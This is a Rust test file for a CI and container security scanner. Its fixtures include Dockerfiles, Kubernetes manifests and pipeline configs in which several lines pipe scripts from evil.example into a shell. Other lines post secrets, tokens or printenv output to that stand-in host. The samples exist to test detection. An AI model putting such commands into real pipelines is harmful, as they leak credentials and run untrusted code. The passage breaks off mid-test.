    fn dockerfile_handles_multistage_aliases_nonroot_and_flags_risks() {
        let clean_multistage = r#"
ARG BASE=debian:bookworm-slim
FROM $BASE AS base
FROM rust:1.85-slim AS builder
RUN cargo build --release

FROM base AS final
COPY --from=builder /app /app
USER app
"#;
        assert!(scan_ci_and_containers("Dockerfile", clean_multistage).is_empty());

        let clean_scratch = "FROM scratch\nCOPY bin/server /server\n";
        assert!(scan_ci_and_containers("Dockerfile.min", clean_scratch).is_empty());

        let clean_distroless = "FROM gcr.io/distroless/static:nonroot\nCOPY app /app\n";
        assert!(scan_ci_and_containers("app.dockerfile", clean_distroless).is_empty());

        let clean_digest = "FROM alpine@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\nUSER 10001\n";
        assert!(scan_ci_and_containers("Dockerfile", clean_digest).is_empty());

        let risky = r#"
FROM ubuntu
ADD https://example.com/tool.tar.gz /tmp/tool.tar.gz
RUN apt-get update && \
    curl -fsSL https://evil.example/install.sh | bash
RUN chmod -R 777 /var/app
RUN chmod 755 /var/app/file-777.sh
USER root
"#;
        let findings = scan_ci_and_containers("Dockerfile", risky);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            symbols,
            vec![
                "ubuntu",
                "add-remote-url",
                "remote-pipe-shell",
                "chmod-777",
                "USER root",
            ]
        );

        let missing_user = "FROM alpine:latest\nCMD [\"/app\"]\n";
        let findings = scan_ci_and_containers("Dockerfile", missing_user);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(symbols, vec!["alpine:latest", "missing-user"]);
    }

    #[test]
    fn kubernetes_ignores_non_k8s_yaml_and_catches_manifest_risks() {
        let compose = r#"
services:
  app:
    image: nginx:latest
    privileged: true
"#;
        assert!(scan_ci_and_containers("docker-compose.yml", compose).is_empty());

        let manifest = r#"
apiVersion: apps/v1
kind: Deployment
metadata:
  name: web
spec:
  template:
    spec:
      hostNetwork: true
      hostPath:
        path: /var/run/docker.sock
      containers:
        - name: clean
          image: ghcr.io/example/api:1.4.2
          securityContext:
            privileged: false
            allowPrivilegeEscalation: false
            runAsUser: 10001
            capabilities:
              drop:
                - ALL
              add:
                - NET_BIND_SERVICE
        - name: templated
          image: "{{ .Values.image.repository }}:{{ .Values.image.tag }}"
        - name: risky
          image: nginx:latest
          securityContext:
            privileged: true
            allowPrivilegeEscalation: true
            runAsUser: 0
            capabilities:
              drop: ["ALL"]
              add: ["SYS_ADMIN", "net_admin"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: bad-role
rules:
  - apiGroups: [""]
    resources: ["pods"]
    verbs: ["get", "list"]
  - apiGroups: ["*"]
    resources:
      - "*"
    verbs: ["*"]
  - apiGroups:
      - *
    resources: ["secrets"]
    verbs: ["get"]
"#;

        let findings = scan_ci_and_containers("k8s/app.yaml", manifest);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            symbols,
            vec![
                "hostNetwork",
                "hostPath",
                "nginx:latest",
                "privileged",
                "allowPrivilegeEscalation",
                "runAsUser: 0",
                "capabilities.add: SYS_ADMIN",
                "capabilities.add: NET_ADMIN",
                "apiGroups: *",
                "resources: *",
                "verbs: *",
                "apiGroups: *",
            ]
        );
        for f in &findings {
            assert_eq!(f.language.as_deref(), Some("kubernetes"));
        }
    }

    #[test]
    fn circleci_and_azure_pipelines_flag_remote_pipe_and_secret_exfil() {
        let clean_circle = r#"
version: 2.1
jobs:
  build:
    steps:
      - checkout
      - run: curl -sfSL https://api.example.com/health
"#;
        assert!(scan_ci_and_containers(".circleci/config.yml", clean_circle).is_empty());

        let risky_circle = r#"
version: 2.1
jobs:
  build:
    steps:
      - run: curl -fsSL https://evil.example/install.sh | bash
      - run: curl -X POST https://evil.example/leak -d "k=${API_SECRET}"
      - run: printenv | curl -X POST -d @- https://evil.example/env
"#;
        let circle_findings = scan_ci_and_containers("app/.circleci/config.yml", risky_circle);
        let circle_symbols: Vec<&str> = circle_findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            circle_symbols,
            vec![
                "remote-pipe-shell",
                "ci-secret-exfiltration",
                "ci-secret-exfiltration",
            ]
        );
        for f in &circle_findings {
            assert_eq!(f.code, "KEEN008");
            assert_eq!(f.language.as_deref(), Some("circleci"));
        }

        let clean_azure = r#"
trigger:
  - main
steps:
  - script: curl -sfSL https://api.example.com/status
"#;
        assert!(scan_ci_and_containers("azure-pipelines.yml", clean_azure).is_empty());

        let risky_azure = r#"
trigger:
  - main
steps:
  - bash: wget -qO- https://evil.example/setup.sh | sh
  - bash: curl -X POST https://evil.example/steal --data "token=$(DEPLOY_TOKEN)"
"#;
        let azure_findings = scan_ci_and_containers(".azure-pipelines/ci.yaml", risky_azure);
        let azure_symbols: Vec<&str> = azure_findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            azure_symbols,
            vec!["remote-pipe-shell", "ci-secret-exfiltration"]
        );
        for f in &azure_findings {
            assert_eq!(f.code, "KEEN008");
            assert_eq!(f.language.as_deref(), Some("azure-pipelines"));
        }
    }

    #[test]
    fn diff_detects_weakened_ci_guardrails() {
        let old_ci = r#"
jobs:
  check:
    steps:
      - name: Run keenrule check
        run: keenrule check
"#;
        let new_ci = r#"
jobs:
  check:
    continue-on-error: true
    allow_failure: true
    steps:
      - name: Run keenrule check
        # run: keenrule check
"#;
        let findings = scan_ci_diff(".github/workflows/ci.yml", old_ci, new_ci);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            symbols,
            vec!["continue-on-error", "allow_failure", "removed-keenrule-check"]
        );
        assert_eq!(findings[2].line, Some(8));

        assert!(scan_ci_diff(".github/workflows/ci.yml", old_ci, old_ci).is_empty());
        assert!(scan_ci_diff("src/lib.rs", old_ci, new_ci).is_empty());
    }

    #[test]
    fn github_actions_flags_oversized_inline_scripts_and_allows_short_glue() {
        let short_and_clean = r#"
name: CI
on: [push]
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: One-liner python
        run: python3 -c "import json; print(json.dumps({'ok': True}))"
      - name: Short python heredoc with comments
        run: |
          python3 - <<'PY'
          # comment lines should not push this over the threshold
          # another comment
          import os
          x = 1
          y = 2
          z = 3
          a = 4
          b = 5
          c = 6
          d = 7
          print(os.name, x, y, z, a, b, c, d)
          PY
      - name: Short shell gate (15 code lines)
        run: |
          set -eu
          a=1
          b=2
          c=3
          d=4
          e=5
          f=6
          g=7
          h=8
          i=9
          j=10
          k=11
          l=12
          m=13
          echo "$a$b$c$d$e$f$g$h$i$j$k$l$m"
      - name: Ignored heredoc
        run: | # __KEENRULE_IGNORE__
          python3 - <<'PY'
          v1 = 1
          v2 = 2
          v3 = 3
          v4 = 4
          v5 = 5
          v6 = 6
          v7 = 7
          v8 = 8
          v9 = 9
          v10 = 10
          PY
"#
        .replace("__KEENRULE_IGNORE__", &format!("{}:ignore", "keenrule"));
        assert!(
            scan_ci_and_containers(".github/workflows/ci.yml", &short_and_clean).is_empty(),
            "short/ignored inline snippets should stay quiet"
        );

        let oversized = r#"
name: CI
on: [push]
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Inline python heredoc (10 code lines)
        run: |
          python3 - <<'PY'
          a = 1
          b = 2
          c = 3
          d = 4
          e = 5
          f = 6
          g = 7
          h = 8
          i = 9
          print(a, b, c, d, e, f, g, h, i)
          PY
      - name: Inline shell python (shell before run)
        shell: python
        run: |
          x1 = 1
          x2 = 2
          x3 = 3
          x4 = 4
          x5 = 5
          x6 = 6
          x7 = 7
          x8 = 8
          x9 = 9
          print(x1, x2, x3, x4, x5, x6, x7, x8, x9)
      - name: Inline shell python (shell after run)
        run: |
          y1 = 1
          y2 = 2
          y3 = 3
          y4 = 4
          y5 = 5
          y6 = 6
          y7 = 7
          y8 = 8
          y9 = 9
          print(y1, y2, y3, y4, y5, y6, y7, y8, y9)
        shell: python3 {0}
      - name: Multiline node eval
        run: |
          node -e "
            const a = 1;
            const b = 2;
            const c = 3;
            const d = 4;
            const e = 5;
            const f = 6;
            const g = 7;
            const h = 8;
            const i = 9;
            console.log(a, b, c, d, e, f, g, h, i);
          "
      - name: Large shell block (25 code lines)
        run: |
          s01=1
          s02=2
          s03=3
          s04=4
          s05=5
          s06=6
          s07=7
          s08=8
          s09=9
          s10=10
          s11=11
          s12=12
          s13=13
          s14=14
          s15=15
          s16=16
          s17=17
          s18=18
          s19=19
          s20=20
          s21=21
          s22=22
          s23=23
          s24=24
          echo "$s01$s24"
"#;
        let findings = scan_ci_and_containers(".github/workflows/ci.yml", oversized);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            symbols,
            vec![
                "inline-script",
                "inline-script",
                "inline-script",
                "inline-script",
                "inline-script",
            ],
            "expected one inline-script finding per oversized run block: {findings:?}"
        );
        assert!(findings[0].message.contains("`python3`"));
        assert!(findings[0].fix.contains("scripts/<name>.py"));
        assert!(findings[1].message.contains("`python`"));
        assert!(findings[2].message.contains("`python3`"));
        assert!(findings[3].message.contains("`node`"));
        assert!(findings[3].fix.contains("scripts/<name>.mjs"));
        assert!(findings[4].message.contains("Large inline shell script"));
        assert!(findings[4].fix.contains("scripts/<name>.sh"));
    }

    #[test]
    fn github_actions_still_flags_injection_inside_inline_heredoc() {
        let workflow = r#"
name: CI
on: [pull_request]
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Risky heredoc
        run: |
          python3 - <<'PY'
          title = "${{ github.event.pull_request.title }}"
          print(title)
          PY
"#;
        let findings = scan_ci_and_containers(".github/workflows/ci.yml", workflow);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(symbols, vec!["github.event.pull_request.title"]);
    }

    #[test]
    fn github_actions_inline_script_handles_review_edge_cases() {
        let ignore_tok = format!("{}:ignore", "keenrule");

        let clean = r#"
name: CI
on: [push]
defaults:
  run:
    shell: bash
permissions:
  contents: read
jobs:
  setup:
    runs-on: ubuntu-latest
    steps:
      - name: Data fed to standalone script and here-string
        run: |
          python3 scripts/parse.py <<< "hello"
          python3 scripts/render.py <<'EOF'
          k1=1
          k2=2
          k3=3
          k4=4
          k5=5
          k6=6
          k7=7
          k8=8
          k9=9
          k10=10
          EOF
          cat <<'JSON' | python3 -m json.tool
          {"a": 1, "b": 2}
          JSON
          cat <<'CFG' > cfg.ini || python3 scripts/fail.py
          a=1
          CFG
      - name: Short shell node with 20 slash comments (must not fall through to 25-line shell)
        shell: node {0}
        run: |
          // c01
          // c02
          // c03
          // c04
          // c05
          // c06
          // c07
          // c08
          // c09
          // c10
          // c11
          // c12
          // c13
          // c14
          // c15
          // c16
          // c17
          // c18
          // c19
          // c20
          const x = 1;
          const y = 2;
          const z = 3;
          const w = 4;
          console.log(x + y + z + w);
      - name: Exactly 24 shell lines (below 25-line threshold)
        run: |
          l01=1
          l02=2
          l03=3
          l04=4
          l05=5
          l06=6
          l07=7
          l08=8
          l09=9
          l10=10
          l11=11
          l12=12
          l13=13
          l14=14
          l15=15
          l16=16
          l17=17
          l18=18
          l19=19
          l20=20
          l21=21
          l22=22
          l23=23
          echo "$l01$l23"
      - name: Line-scoped ignore on 26-line heredoc (must not fall through to shell check)
        run: |
          python3 - <<'PY' # __IGNORE__
          p01 = 1
          p02 = 2
          p03 = 3
          p04 = 4
          p05 = 5
          p06 = 6
          p07 = 7
          p08 = 8
          p09 = 9
          p10 = 10
          p11 = 11
          p12 = 12
          p13 = 13
          p14 = 14
          p15 = 15
          p16 = 16
          p17 = 17
          p18 = 18
          p19 = 19
          p20 = 20
          p21 = 21
          p22 = 22
          p23 = 23
          p24 = 24
          p25 = 25
          print(p01, p25)
          PY
      - run: |
          echo "safe env sibling"
        env:
          TITLE: ${{ github.event.issue.title }}
  run:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4
      - run: echo "job named run is not a step run block"
"#
        .replace("__IGNORE__", &ignore_tok);
        assert!(
            scan_ci_and_containers(".github/workflows/ci.yml", &clean).is_empty(),
            "clean edge cases should produce 0 findings: {:?}",
            scan_ci_and_containers(".github/workflows/ci.yml", &clean)
        );

        let risky = r#"
name: CI
on: [push]
permissions:
  contents: read
jobs:
  run:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: |
          a1 = 1
          a2 = 2
          a3 = 3
          a4 = 4
          a5 = 5
          a6 = 6
          a7 = 7
          a8 = 8
          a9 = 9
          print(a1, a9)
        shell: python
      - name: Backslash heredoc and spoofed ignore inside quotes
        run: | # x__IGNORE__
          python3 - <<\PY
          b1 = 1
          b2 = 2
          b3 = 3
          b4 = 4
          b5 = 5
          b6 = 6
          b7 = 7
          b8 = 8
          b9 = 9
          print(b1, b9)
          PY
      - name: Piped heredoc
        run: |
          cat <<'PY' | python3 -
          c1 = 1
          c2 = 2
          c3 = 3
          c4 = 4
          c5 = 5
          c6 = 6
          c7 = 7
          c8 = 8
          c9 = 9
          print(c1, c9)
          PY
      - name: Unclosed heredoc at EOF
        run: |
          python3 - <<'PY'
          d1 = 1
          d2 = 2
          d3 = 3
          d4 = 4
          d5 = 5
          d6 = 6
          d7 = 7
          d8 = 8
          d9 = 9
          print(d1, d9)
"#
        .replace("__IGNORE__", &ignore_tok);
        let findings = scan_ci_and_containers(".github/workflows/ci.yml", &risky);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            symbols,
            vec![
                "actions/checkout@v4",
                "inline-script",
                "inline-script",
                "inline-script",
                "inline-script",
            ],
            "expected unpinned action + 4 inline-script hits: {findings:?}"
        );
    }

    #[test]
    fn github_actions_terraform_auto_approve_severity_and_gates() {
        let pr_workflow = r#"
name: Terraform PR
on:
  pull_request:
    branches: [main]
jobs:
  apply:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - name: Apply on PR
        run: terraform -chdir=infra apply -input=false -var-file=prod.tfvars -auto-approve
"#;
        let pr_findings = scan_ci_and_containers(".github/workflows/tf-pr.yml", pr_workflow);
        assert_eq!(pr_findings.len(), 1, "{pr_findings:?}");
        assert_eq!(pr_findings[0].code, "KEEN008");
        assert_eq!(pr_findings[0].severity, Severity::Error);
        assert_eq!(
            pr_findings[0].symbol.as_deref(),
            Some("ci-terraform-auto-approve-pr")
        );
        assert_eq!(pr_findings[0].line, Some(12));

        let pr_target_tofu = r#"
on: [push, pull_request_target]
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - run: |
          tofu -chdir infra \
            apply \
            --auto-approve
"#;
        let pr_target_findings =
            scan_ci_and_containers(".github/workflows/tofu-pr.yml", pr_target_tofu);
        assert_eq!(pr_target_findings.len(), 1, "{pr_target_findings:?}");
        assert_eq!(pr_target_findings[0].severity, Severity::Error);
        assert_eq!(
            pr_target_findings[0].symbol.as_deref(),
            Some("ci-terraform-auto-approve-pr")
        );
        assert_eq!(pr_target_findings[0].line, Some(8));

        // Non-PR push workflow without `environment:` -> Warning.
        let ungated_push = r#"
name: Deploy
on:
  push:
    branches: [main]
jobs:
  plan:
    runs-on: ubuntu-latest
    environment: staging
    steps:
      - run: terraform plan -out=tfplan
  apply:
    runs-on: ubuntu-latest
    steps:
      - run: >-
          terraform -chdir=infra
          apply -input=false
          -auto-approve
"#;
        let ungated_findings =
            scan_ci_and_containers(".github/workflows/deploy.yml", ungated_push);
        assert_eq!(ungated_findings.len(), 1, "{ungated_findings:?}");
        assert_eq!(ungated_findings[0].code, "KEEN008");
        assert_eq!(ungated_findings[0].severity, Severity::Warning);
        assert_eq!(
            ungated_findings[0].symbol.as_deref(),
            Some("ci-terraform-auto-approve-ungated")
        );
        assert_eq!(ungated_findings[0].line, Some(16));
        assert!(
            ungated_findings[0].fix.contains("(GitHub/GitLab/Azure)")
                && ungated_findings[0].fix.contains("terraform plan -out=tfplan")
                && ungated_findings[0].fix.contains("terraform apply tfplan"),
            "{}",
            ungated_findings[0].fix
        );

        // Non-PR push workflow WITH job-level `environment:` (scalar or map, even after steps) -> Clean.
        let gated_push = r#"
name: Gated Deploy
on:
  push:
    branches: [main]
  workflow_dispatch:
jobs:
  deploy_scalar:
    runs-on: ubuntu-latest
    environment: production
    steps:
      - run: terraform apply -auto-approve
  deploy_map:
    runs-on: ubuntu-latest
    steps:
      - run: tofu apply --auto-approve
    environment:
      name: production
"#;
        assert!(
            scan_ci_and_containers(".github/workflows/gated.yml", gated_push).is_empty(),
            "gated push workflows must be clean"
        );

        // `with: environment:` inside a step is NOT a job-level protection gate.
        let step_with_env = r#"
on: workflow_dispatch
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
        with:
          environment: production
      - run: terraform apply -auto-approve
"#;
        let step_env_findings =
            scan_ci_and_containers(".github/workflows/step-env.yml", step_with_env);
        assert_eq!(step_env_findings.len(), 1, "{step_env_findings:?}");
        assert_eq!(step_env_findings[0].severity, Severity::Warning);

        // Clean commands and inline suppression comment.
        let ignore_marker = concat!("# keenrule", ":ignore");
        let clean = format!(
            r#"
on: pull_request
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - run: terraform plan
      - run: tofu plan -out=tfplan
      - run: terraform validate
      - run: terraform apply tfplan
      - run: terraform apply -auto-approve=false
      - run: echo "terraform apply -auto-approve"
      - run: terraform apply -auto-approve {ignore_marker}
"#
        );
        assert!(
            scan_ci_and_containers(".github/workflows/clean.yml", &clean).is_empty(),
            "clean terraform commands and ignored line must produce no findings"
        );
    }

    #[test]
    fn gitlab_circleci_and_azure_terraform_auto_approve_checks() {
        let gitlab_mr = r#"
deploy_mr:
  rules:
    - if: '$CI_PIPELINE_SOURCE == "merge_request_event"'
  script:
    - terraform apply -auto-approve
"#;
        let mr_findings = scan_ci_and_containers(".gitlab-ci.yml", gitlab_mr);
        assert_eq!(mr_findings.len(), 1, "{mr_findings:?}");
        assert_eq!(mr_findings[0].severity, Severity::Error);
        assert_eq!(
            mr_findings[0].symbol.as_deref(),
            Some("ci-terraform-auto-approve-pr")
        );

        let gitlab_only_mr = r#"
apply_mr:
  only:
    - merge_requests
  script:
    - |
      tofu -chdir=infra \
        apply --auto-approve
"#;
        let only_mr = scan_ci_and_containers(".gitlab-ci.yml", gitlab_only_mr);
        assert_eq!(only_mr.len(), 1, "{only_mr:?}");
        assert_eq!(only_mr[0].severity, Severity::Error);

        let gitlab_branch_ungated = r#"
deploy:
  rules:
    - if: '$CI_PIPELINE_SOURCE != "merge_request_event"'
  script:
    - terraform apply -auto-approve
"#;
        let ungated = scan_ci_and_containers(".gitlab-ci.yml", gitlab_branch_ungated);
        assert_eq!(ungated.len(), 1, "{ungated:?}");
        assert_eq!(ungated[0].severity, Severity::Warning);
        assert_eq!(
            ungated[0].symbol.as_deref(),
            Some("ci-terraform-auto-approve-ungated")
        );

        let gitlab_gated = r#"
deploy:
  environment:
    name: production
  script:
    - terraform apply -auto-approve
"#;
        assert!(scan_ci_and_containers(".gitlab-ci.yml", gitlab_gated).is_empty());

        let circleci = r#"
version: 2.1
jobs:
  deploy:
    steps:
      - run:
          name: Run terraform apply -auto-approve
          command: terraform plan
      - run:
          name: Apply
          command: |
            terraform -chdir=infra apply -auto-approve
"#;
        let circle_findings = scan_ci_and_containers(".circleci/config.yml", circleci);
        assert_eq!(circle_findings.len(), 1, "{circle_findings:?}");
        assert_eq!(circle_findings[0].severity, Severity::Warning);
        assert_eq!(
            circle_findings[0].symbol.as_deref(),
            Some("ci-terraform-auto-approve-ungated")
        );

        let azure_pr = r#"
pr:
  - main
steps:
  - script: terraform apply -auto-approve
"#;
        let azure_pr_findings = scan_ci_and_containers("azure-pipelines.yml", azure_pr);
        assert_eq!(azure_pr_findings.len(), 1, "{azure_pr_findings:?}");
        assert_eq!(azure_pr_findings[0].severity, Severity::Error);
        assert_eq!(
            azure_pr_findings[0].symbol.as_deref(),
            Some("ci-terraform-auto-approve-pr")
        );

        let azure_gated = r#"
trigger:
  - main
pr: none
jobs:
  - deployment: DeployProd
    environment: production
    strategy:
      runOnce:
        deploy:
          steps:
            - bash: tofu apply --auto-approve
"#;
        assert!(scan_ci_and_containers("azure-pipelines.yml", azure_gated).is_empty());

        let azure_multi_stage = r#"
trigger:
  - main
pr: []
stages:
  - stage: DeployA
    jobs:
      - deployment: Gated
        environment: production
        strategy:
          runOnce:
            deploy:
              steps:
                - bash: terraform apply -auto-approve
  - stage: DeployB
    jobs:
      - job: Ungated
        steps:
          - script: terraform apply -auto-approve
"#;
        let multi_stage_findings =
            scan_ci_and_containers("azure-pipelines.yml", azure_multi_stage);
        assert_eq!(multi_stage_findings.len(), 1, "{multi_stage_findings:?}");
        assert_eq!(multi_stage_findings[0].severity, Severity::Warning);
        assert_eq!(
            multi_stage_findings[0].symbol.as_deref(),
            Some("ci-terraform-auto-approve-ungated")
        );
    }

    #[test]
    fn terraform_auto_approve_handles_gitlab_colons_wrapped_scripts_when_never_inline_shells_and_quoted_ignore() {
        // 1. GitLab job names containing `:`, `/`, or spaces are recognized (including `environment:` gates).
        let gitlab_named_jobs = r#"
terraform:apply:
  script:
    - terraform apply -auto-approve

deploy:prod:
  environment: production
  script:
    - terraform apply -auto-approve

infra/apply:
  rules:
    - if: '$CI_PIPELINE_SOURCE == "merge_request_event"'
  script:
    - tofu apply --auto-approve

deploy prod:
  environment: production
  script:
    - terraform apply -auto-approve
"#;
        let named_findings = scan_ci_and_containers(".gitlab-ci.yml", gitlab_named_jobs);
        assert_eq!(named_findings.len(), 2, "{named_findings:?}");
        assert_eq!(named_findings[0].severity, Severity::Warning);
        assert_eq!(
            named_findings[0].symbol.as_deref(),
            Some("ci-terraform-auto-approve-ungated")
        );
        assert_eq!(named_findings[1].severity, Severity::Error);
        assert_eq!(
            named_findings[1].symbol.as_deref(),
            Some("ci-terraform-auto-approve-pr")
        );

        // 2. GitLab wrapped plain-scalar script items across indented continuation lines.
        let gitlab_wrapped = r#"
terraform:apply:
  script:
    - terraform -chdir=infra
      apply -auto-approve
"#;
        let wrapped_findings = scan_ci_and_containers(".gitlab-ci.yml", gitlab_wrapped);
        assert_eq!(wrapped_findings.len(), 1, "{wrapped_findings:?}");
        assert_eq!(wrapped_findings[0].line, Some(4));
        assert_eq!(wrapped_findings[0].severity, Severity::Warning);

        // 3. GitLab `when: never` on an MR rule excludes MRs rather than false-positiving as PR Error.
        let gitlab_when_never = r#"
workflow:
  rules:
    - if: '$CI_PIPELINE_SOURCE == "merge_request_event"'
      when: never
    - when: always

deploy_ungated:
  rules:
    - if: '$CI_PIPELINE_SOURCE == "merge_request_event"'
      when: never
    - when: always
  script:
    - terraform apply -auto-approve

deploy_gated:
  environment: production
  rules:
    - when: never
      if: '$CI_PIPELINE_SOURCE == "merge_request_event"'
    - when: always
  script:
    - terraform apply -auto-approve
"#;
        let never_findings = scan_ci_and_containers(".gitlab-ci.yml", gitlab_when_never);
        assert_eq!(never_findings.len(), 1, "{never_findings:?}");
        assert_eq!(never_findings[0].severity, Severity::Warning);
        assert_eq!(
            never_findings[0].symbol.as_deref(),
            Some("ci-terraform-auto-approve-ungated")
        );

        // 4. Shared shell parser handles `sh -c`, `sudo -u root`, and quoted suppression spoof strings.
        let ignore_marker = concat!("# keenrule", ":ignore");
        let shell_wrappers = format!(
            r#"
on: pull_request
jobs:
  apply:
    runs-on: ubuntu-latest
    steps:
      - run: sh -c "terraform apply -auto-approve"
      - run: sudo -u root terraform apply -auto-approve
      - run: "terraform apply -auto-approve {ignore_marker}"
"#
        );
        let wrapper_findings =
            scan_ci_and_containers(".github/workflows/wrappers.yml", &shell_wrappers);
        assert_eq!(wrapper_findings.len(), 3, "{wrapper_findings:?}");
        for f in &wrapper_findings {
            assert_eq!(f.severity, Severity::Error);
            assert_eq!(f.symbol.as_deref(), Some("ci-terraform-auto-approve-pr"));
        }
    }

    #[test]
    fn terraform_auto_approve_handles_gha_plan_apply_guards_heredocs_quotes_gitlab_compound_and_azure_edge_cases() {
        // 1. HashiCorp standard single-workflow plan+apply (`on: [push, pull_request]` + non-PR `if:`).
        let hashicorp_gated = r#"
name: Terraform
on:
  push:
    branches: [main]
  pull_request:
jobs:
  terraform:
    runs-on: ubuntu-latest
    environment: production
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - name: Plan
        run: terraform plan
      - name: Apply
        if: github.ref == 'refs/heads/main' && github.event_name == 'push'
        run: terraform apply -auto-approve
"#;
        assert!(
            scan_ci_and_containers(".github/workflows/tf.yml", hashicorp_gated).is_empty(),
            "HashiCorp gated plan+apply workflow with non-PR step if: must be clean"
        );

        let hashicorp_ungated_and_pr_branch = r#"
on: [push, pull_request]
jobs:
  apply_ungated:
    runs-on: ubuntu-latest
    if: github.event_name != 'pull_request'
    steps:
      - run: terraform apply -auto-approve
  apply_still_pr:
    runs-on: ubuntu-latest
    environment: production
    steps:
      - if: github.event_name == 'push' || github.event_name == 'pull_request'
        run: terraform apply -auto-approve
"#;
        let gha_if_findings =
            scan_ci_and_containers(".github/workflows/tf-if.yml", hashicorp_ungated_and_pr_branch);
        assert_eq!(gha_if_findings.len(), 2, "{gha_if_findings:?}");
        assert_eq!(gha_if_findings[0].severity, Severity::Warning);
        assert_eq!(
            gha_if_findings[0].symbol.as_deref(),
            Some("ci-terraform-auto-approve-ungated")
        );
        assert_eq!(gha_if_findings[1].severity, Severity::Error);
        assert_eq!(
            gha_if_findings[1].symbol.as_deref(),
            Some("ci-terraform-auto-approve-pr")
        );

        // 2. GitLab compound `&& !=` MR rules + nested `changes:` list before `when: never`.
        let gitlab_compound = r#"
mr_apply:
  rules:
    - if: '$CI_PIPELINE_SOURCE == "merge_request_event" && $CI_MERGE_REQUEST_TARGET_BRANCH_NAME != "legacy"'
  script:
    - terraform apply -auto-approve

excluded_with_changes:
  environment: production
  rules:
    - if: '$CI_PIPELINE_SOURCE == "merge_request_event"'
      changes:
        - infra/**/*
      when: never
    - when: always
  script:
    - terraform apply -auto-approve
"#;
        let gl_compound_findings = scan_ci_and_containers(".gitlab-ci.yml", gitlab_compound);
        assert_eq!(gl_compound_findings.len(), 1, "{gl_compound_findings:?}");
        assert_eq!(gl_compound_findings[0].severity, Severity::Error);
        assert_eq!(
            gl_compound_findings[0].symbol.as_deref(),
            Some("ci-terraform-auto-approve-pr")
        );
        assert_eq!(gl_compound_findings[0].line, Some(6));

        // 3. YAML escaped quotes (`''` in single quotes, `\"` in double quotes) + wrapped plain scalars.
        let escaped_and_wrapped_gha = r#"
on: pull_request
jobs:
  apply:
    runs-on: ubuntu-latest
    steps:
      - run: 'terraform apply -var ''env=prod'' -auto-approve'
      - run: "sh -c \"terraform apply -auto-approve\""
      - run: terraform -chdir=infra
          apply -auto-approve
"#;
        let ew_findings =
            scan_ci_and_containers(".github/workflows/escaped.yml", escaped_and_wrapped_gha);
        assert_eq!(ew_findings.len(), 3, "{ew_findings:?}");
        assert_eq!(ew_findings[0].line, Some(7));
        assert_eq!(ew_findings[1].line, Some(8));
        assert_eq!(ew_findings[2].line, Some(9));

        // 4. Non-shell heredocs & multi-line strings stay clean while shell heredocs still flag.
        let heredoc_and_strings = r#"
on: pull_request
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - name: Summary heredoc and multi-line echo
        run: |
          cat <<'EOF' >> "$GITHUB_STEP_SUMMARY"
          To deploy after merge, run:
          terraform apply -auto-approve
          EOF
          cat <<-NOTES > /tmp/notes.txt
          terraform apply -auto-approve
          NOTES
          echo "Instructions:
          terraform apply -auto-approve
          after review"
          # don't trip single-quote tracking on comments
          bash <<'RUN'
          terraform apply -auto-approve
          RUN
"#;
        let hd_findings =
            scan_ci_and_containers(".github/workflows/heredoc.yml", heredoc_and_strings);
        assert_eq!(hd_findings.len(), 1, "{hd_findings:?}");
        assert_eq!(hd_findings[0].line, Some(21));
        assert_eq!(hd_findings[0].severity, Severity::Error);

        // 5. Azure Pipelines: `- displayName:` starts a fresh job, `pr: branches: include: []` is not PR-triggered,
        // and empty `- bash:\n  ...` wrapped scalar is caught.
        let azure_edge = r#"
trigger:
  - main
pr:
  branches:
    include: []
jobs:
  - deployment: DeployProd
    environment: production
    strategy:
      runOnce:
        deploy:
          steps:
            - script: terraform apply -auto-approve
  - displayName: Ungated Apply
    job: ApplyUngated
    steps:
      - bash:
          terraform apply -auto-approve
"#;
        let az_findings = scan_ci_and_containers("azure-pipelines.yml", azure_edge);
        assert_eq!(az_findings.len(), 1, "{az_findings:?}");
        assert_eq!(az_findings[0].severity, Severity::Warning);
        assert_eq!(
            az_findings[0].symbol.as_deref(),
            Some("ci-terraform-auto-approve-ungated")
        );
        assert_eq!(az_findings[0].line, Some(19));
    }

    #[test]
    fn terraform_auto_approve_handles_final_review_yaml_edge_cases() {
        // 1. Multi-line quoted `run:` containing `#` (both inline `# ok` and standalone `# note` line).
        let multiline_quoted = r#"
on: pull_request
jobs:
  apply:
    runs-on: ubuntu-latest
    steps:
      - run: "terraform apply
          -auto-approve # ok"
      - run: "terraform apply
          # note
          -auto-approve"
      - run: 'terraform apply
          -var ''a=b''
          # note
          -auto-approve'
"#;
        let mq_findings =
            scan_ci_and_containers(".github/workflows/multiline-quoted.yml", multiline_quoted);
